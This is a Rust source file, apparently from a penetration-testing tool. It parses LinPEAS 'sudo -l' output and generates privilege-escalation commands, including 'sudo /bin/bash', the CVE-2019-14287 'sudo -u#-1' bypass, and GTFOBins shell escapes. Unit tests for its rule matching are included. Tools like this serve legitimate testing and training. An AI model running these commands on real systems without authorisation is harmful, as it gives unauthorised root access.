//! Analyze sudo -l findings from LinPEAS output.

use regex::Regex;
use std::sync::OnceLock;

use crate::model::{lookup_sudo, Finding};
use crate::util::{basename, first_token, normalize_binary_name, split_ws_once};

/// A parsed sudoers rule from `sudo -l` output (v2: keeps the argument pattern).
#[derive(Clone, Debug)]
pub struct SudoRule {
    pub binary: String,
    pub full_path: String,
    pub nopasswd: bool,
    pub sudo_user: String,
    pub full_cmd: String,
    /// Fixed arguments / glob pattern after the binary ("" = any args allowed).
    pub args_pattern: String,
}

fn rule_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)\(([^)]+)\)\s+(NOPASSWD\s*:\s*)?(.+)").unwrap())
}

fn not_root_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)!\s*root").unwrap())
}

fn dash_c_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"-c\s+'([^']+)'").unwrap())
}

fn sudo_version_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"(?i)Sudo version\s+(\d+\.\d+(?:\.\d+)?(?:p\d+)?)").unwrap()
    })
}

fn flag_prefix_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"^(?:[A-Za-z_]+\s*:\s*)+").unwrap())
}

fn version_parse_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"^(\d+)\.(\d+)(?:\.(\d+))?(?:p(\d+))?").unwrap())
}

// CVE-2019-14287 is patched in sudo 1.8.28.
const NOT_ROOT_PATCHED_CUTOFF: (u32, u32, u32, u32) = (1, 8, 28, 0);

/// Return (binary_name, full_path, nopasswd, sudo_user, full_cmd) tuples from
/// sudo -l section text. `full_cmd` preserves any fixed argument after the binary.
pub fn parse_sudo_rules(section_text: &str) -> Vec<(String, String, bool, String, String)> {
    parse_sudo_rules_full(section_text)
        .into_iter()
        .map(|r| (r.binary, r.full_path, r.nopasswd, r.sudo_user, r.full_cmd))
        .collect()
}

/// Parse every sudoers rule including the argument pattern after the binary.
pub fn parse_sudo_rules_full(section_text: &str) -> Vec<SudoRule> {
    let mut rules: Vec<SudoRule> = Vec::new();
    let mut seen: Vec<String> = Vec::new();

    for line in section_text.lines() {
        let Some(caps) = rule_re().captures(line) else {
            continue;
        };
        let sudo_user = caps[1].trim().to_string();
        let nopasswd = caps
            .get(2)
            .map(|m| !m.as_str().is_empty())
            .unwrap_or(false)
            || line.to_uppercase().contains("NOPASSWD");
        let raw = caps[3].trim();
        let cmd_part = flag_prefix_re().replace(raw, "").to_string();
        let cmd_part = cmd_part.trim().to_string();
        let cmd = first_token(&cmd_part).to_string();
        let args_pattern = split_ws_once(&cmd_part)
            .1
            .map(|r| r.trim().to_string())
            .unwrap_or_default();

        if cmd.to_uppercase() == "ALL" {
            if !seen.iter().any(|s| s == "ALL") {
                seen.push("ALL".to_string());
                rules.push(SudoRule {
                    binary: "ALL".to_string(),
                    full_path: "ALL".to_string(),
                    nopasswd,
                    sudo_user,
                    full_cmd: cmd_part,
                    args_pattern,
                });
            }
            continue;
        }
        let name = basename(&cmd).to_string();
        if !name.is_empty() && !seen.iter().any(|s| s == &name) {
            seen.push(name.clone());
            rules.push(SudoRule {
                binary: name,
                full_path: cmd,
                nopasswd,
                sudo_user,
                full_cmd: cmd_part,
                args_pattern,
            });
        }
    }
    rules
}

/// True when the sudoers rule puts no restriction on arguments.
pub fn args_unrestricted(pattern: &str) -> bool {
    let p = pattern.trim();
    p.is_empty() || p == "*"
}

/// Minimal glob matcher supporting `*` (used for `sudo` argument patterns).
pub fn glob_match(pattern: &str, text: &str) -> bool {
    let p: Vec<char> = pattern.chars().collect();
    let t: Vec<char> = text.chars().collect();
    let (mut pi, mut ti) = (0usize, 0usize);
    let mut star: Option<usize> = None;
    let mut mark = 0usize;
    while ti < t.len() {
        if pi < p.len() && p[pi] == t[ti] {
            pi += 1;
            ti += 1;
        } else if pi < p.len() && p[pi] == '*' {
            star = Some(pi);
            pi += 1;
            mark = ti;
        } else if let Some(s) = star {
            pi = s + 1;
            mark += 1;
            ti = mark;
        } else {
            return false;
        }
    }
    while pi < p.len() && p[pi] == '*' {
        pi += 1;
    }
    pi == p.len()
}

/// Can a command with `args` run under a sudoers rule with `pattern`?
pub fn command_args_compatible(pattern: &str, args: &str) -> bool {
    let p = pattern.trim();
    if args_unrestricted(p) {
        return true;
    }
    let args = args.trim();
    if p.contains('*') {
        glob_match(p, args)
    } else {
        p == args
    }
}

/// Binaries that drop into an interactive editor/shell, where a fixed
/// argument usually still allows a shell escape (e.g. `sudo vim /file` →
/// `:shell`).
const INTERACTIVE_ESCAPE_BINARIES: [&str; 24] = [
    "vim", "vi", "nvim", "less", "more", "man", "ed", "nano", "emacs", "awk", "gawk", "mawk",
    "python", "python2", "python3", "perl", "ruby", "lua", "node", "nodejs", "ftp", "sftp",
    "gdb", "git",
];

pub fn is_interactive_binary(name: &str) -> bool {
    INTERACTIVE_ESCAPE_BINARIES.contains(&name)
}

pub fn parse_sudo_section(section_text: &str) -> Vec<String> {
    parse_sudo_rules(section_text)
        .into_iter()
        .map(|(name, _, _, _, _)| name)
        .collect()
}

fn prefix_sudo(commands: &[String], binary: &str, full_path: &str, sudo_user: &str) -> Vec<String> {
    // Omit -u for root/ALL; include for specific users like "will".
    let raw_user = sudo_user.split(':').next().unwrap_or("").trim();
    let user_flag = if !matches!(raw_user.to_uppercase().as_str(), "ROOT" | "ALL" | "") {
        format!("-u {raw_user} ")
    } else {
        String::new()
    };

    commands
        .iter()
        .map(|cmd| {
            let (first, rest) = split_ws_once(cmd);
            if first == binary {
                let rest = rest.unwrap_or("");
                format!("sudo {user_flag}{full_path} {rest}")
                    .trim_end()
                    .to_string()
            } else {
                format!("sudo {user_flag}{cmd}")
            }
        })
        .collect()
}

fn parse_sudo_version(version_str: &str) -> (u32, u32, u32, u32) {
    let Some(c) = version_parse_re().captures(version_str) else {
        return (0, 0, 0, 0);
    };
    let g = |i: usize| -> u32 {
        c.get(i)
            .and_then(|m| m.as_str().parse::<u32>().ok())
            .unwrap_or(0)
    };
    (g(1), g(2), g(3), g(4))
}

fn extract_interactive_escape(commands: &[String]) -> Option<String> {
    for cmd in commands {
        if let Some(c) = dash_c_re().captures(cmd) {
            return Some(c[1].to_string());
        }
    }
    None
}

fn build_not_root_bypass_finding(
    binary: &str,
    full_path: &str,
    full_cmd: &str,
    section_text: &str,
) -> Finding {
    let severity: &str;
    let mut note: Option<String> = None;

    match sudo_version_re().captures(section_text) {
        None => {
            severity = "CRITICAL";
            note = Some(
                "sudo version not detected — CVE-2019-14287 affects sudo < 1.8.28; verify with `sudo -V`"
                    .to_string(),
            );
        }
        Some(c) => {
            let ver_str = &c[1];
            let version = parse_sudo_version(ver_str);
            if version < NOT_ROOT_PATCHED_CUTOFF {
                severity = "CRITICAL";
            } else {
                severity = "INFO";
                note = Some(format!(
                    "sudo {ver_str} is >= 1.8.28 (patched against CVE-2019-14287) — the -u#-1 bypass will not work"
                ));
            }
        }
    }

    let mut commands: Vec<String> = vec![
        "# CVE-2019-14287: sudo (ALL, !root) exclusion bypass via negative UID".to_string(),
        format!("sudo -u#-1 {full_cmd}"),
    ];

    for candidate in normalize_binary_name(binary) {
        let cmds = lookup_sudo(&candidate);
        if let Some(escape) = extract_interactive_escape(&cmds) {
            commands.push(format!(
                "# Once inside {binary}, escape to a shell: {escape}"
            ));
            break;
        }
    }
    if let Some(n) = &note {
        commands.push(format!("# {n}"));
    }

    Finding {
        binary: Some(binary.to_string()),
        full_path: Some(full_path.to_string()),
        severity: severity.to_string(),
        ftype: "sudo_not_root_bypass".to_string(),
        cve: Some("CVE-2019-14287".to_string()),
        nopasswd: Some(true),
        commands,
        ..Default::default()
    }
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    let mut findings: Vec<Finding> = Vec::new();

    for rule in parse_sudo_rules_full(section_text) {
        let binary = rule.binary.clone();
        let full_path = rule.full_path.clone();
        let nopasswd = rule.nopasswd;
        let sudo_user = rule.sudo_user.clone();
        let full_cmd = rule.full_cmd.clone();

        if binary == "ALL" {
            findings.push(Finding {
                binary: Some("ALL".to_string()),
                full_path: Some("ALL".to_string()),
                severity: "CRITICAL".to_string(),
                ftype: "sudo".to_string(),
                nopasswd: Some(nopasswd),
                commands: vec!["sudo /bin/bash".to_string(), "sudo su".to_string()],
                ..Default::default()
            });
            continue;
        }

        // CVE-2019-14287: "(ALL, !root) NOPASSWD: <cmd>"
        if nopasswd && not_root_re().is_match(&sudo_user) {
            findings.push(build_not_root_bypass_finding(
                binary.as_str(),
                &full_path,
                &full_cmd,
                section_text,
            ));
            continue;
        }

        let mut commands: Vec<String> = Vec::new();
        let mut matched_as: Option<String> = None;
        let mut note: Option<String> = None;

        for candidate in normalize_binary_name(&binary) {
            let cmds = lookup_sudo(&candidate);
            if cmds.is_empty() {
                continue;
            }
            matched_as = Some(candidate.clone());
            let unrestricted = args_unrestricted(&rule.args_pattern);
            if unrestricted {
                commands = prefix_sudo(&cmds, &candidate, &full_path, &sudo_user);
                if !rule.args_pattern.trim().is_empty() {
                    note = Some(format!(
                        "sudoers rule allows: {full_cmd} (wildcard arguments)"
                    ));
                }
            } else {
                let compatible: Vec<String> = cmds
                    .iter()
                    .filter(|c| {
                        let args = split_ws_once(c).1.unwrap_or("");
                        command_args_compatible(&rule.args_pattern, args)
                    })
                    .cloned()
                    .collect();
                if !compatible.is_empty() {
                    commands = prefix_sudo(&compatible, &candidate, &full_path, &sudo_user);
                    note = Some(format!(
                        "sudoers rule allows: {full_cmd} — filtered to the GTFOBins commands compatible with the allowed arguments"
                    ));
                } else if is_interactive_binary(&candidate) {
                    commands = prefix_sudo(&cmds, &candidate, &full_path, &sudo_user);
                    note = Some(format!(
                        "sudoers rule restricts arguments to '{}' — the GTFOBins flags below may be refused, but an interactive shell escape inside {} usually still works. Verify with: sudo -l",
                        rule.args_pattern, candidate
                    ));
                } else {
                    note = Some(format!(
                        "sudoers rule restricts arguments to '{}' — no GTFOBins command for {} matches the allowed arguments; not directly exploitable through this rule",
                        rule.args_pattern, candidate
                    ));
                    commands = Vec::new();
                }
            }
            break;
        }

        let restricted_incompatible = note
            .as_deref()
            .is_some_and(|n| n.contains("not directly exploitable"));
        let severity = if restricted_incompatible {
            "INFO"
        } else if nopasswd {
            "CRITICAL"
        } else if !commands.is_empty() {
            "HIGH"
        } else {
            "INFO"
        };

        let mut finding = Finding {
            binary: Some(binary.clone()),
            full_path: Some(full_path),
            severity: severity.to_string(),
            ftype: "sudo".to_string(),
            nopasswd: Some(nopasswd),
            commands,
            note,
            ..Default::default()
        };
        if let Some(m) = matched_as {
            if m != binary {
                finding.matched_as = Some(m);
            }
        }
        findings.push(finding);
    }

    findings
}

#[cfg(test)]
mod arg_tests {
    use super::*;

    #[test]
    fn glob_and_compat() {
        assert!(glob_match("/var/www/*", "/var/www/x"));
        assert!(!glob_match("/var/www/*", "/etc/x"));
        assert!(glob_match("*", "anything here"));
        assert!(args_unrestricted(""));
        assert!(args_unrestricted(" * "));
        assert!(command_args_compatible("", "-c ':shell'"));
        assert!(command_args_compatible("/var/www/*", " /var/www/index.html"));
        assert!(!command_args_compatible("/var/www/*", "-c ':shell'"));
        assert!(command_args_compatible("/tmp/x -l", " /tmp/x -l"));
        assert!(!command_args_compatible("/tmp/x -l", " -l"));
    }

    #[test]
    fn parses_full_rule_args() {
        let text = "User www-data may run the following commands on box:\n    (root) NOPASSWD: /usr/bin/vim /var/www/html/index.html\n    (ALL : ALL) /usr/bin/find *\n";
        let rules = parse_sudo_rules_full(text);
        assert_eq!(rules.len(), 2);
        assert_eq!(rules[0].binary, "vim");
        assert_eq!(rules[0].args_pattern, "/var/www/html/index.html");
        assert!(rules[0].nopasswd);
        assert_eq!(rules[1].binary, "find");
        assert_eq!(rules[1].args_pattern, "*");
        assert!(!rules[1].nopasswd);
    }

    #[test]
    fn restricted_tar_rule_is_not_promoted() {
        // tar with fixed args: GTFOBins shell needs --checkpoint-action flags
        let text = "(root) NOPASSWD: /usr/bin/tar -xf /tmp/backup.tar\n";
        let fs = analyze(text);
        assert_eq!(fs.len(), 1);
        assert_eq!(fs[0].severity, "INFO");
        assert!(fs[0].commands.is_empty());
        assert!(fs[0].note.as_deref().unwrap().contains("restricts arguments"));

        // vim with fixed args: interactive escape still possible -> needs-check
        let text = "(root) NOPASSWD: /usr/bin/vim /var/www/html/index.html\n";
        let fs = analyze(text);
        assert_eq!(fs[0].severity, "CRITICAL");
        assert!(fs[0].note.as_deref().unwrap().contains("restricts arguments"));
        assert!(fs[0].commands[0].contains("sudo /usr/bin/vim"));

        // wildcard args -> unrestricted, no restriction note
        let text = "(root) NOPASSWD: /usr/bin/find *\n";
        let fs = analyze(text);
        assert_eq!(fs[0].severity, "CRITICAL");
        assert!(fs[0].commands[0].contains("sudo /usr/bin/find"));
        assert!(!fs[0].note.as_deref().unwrap_or("").contains("restricts"));
    }
}

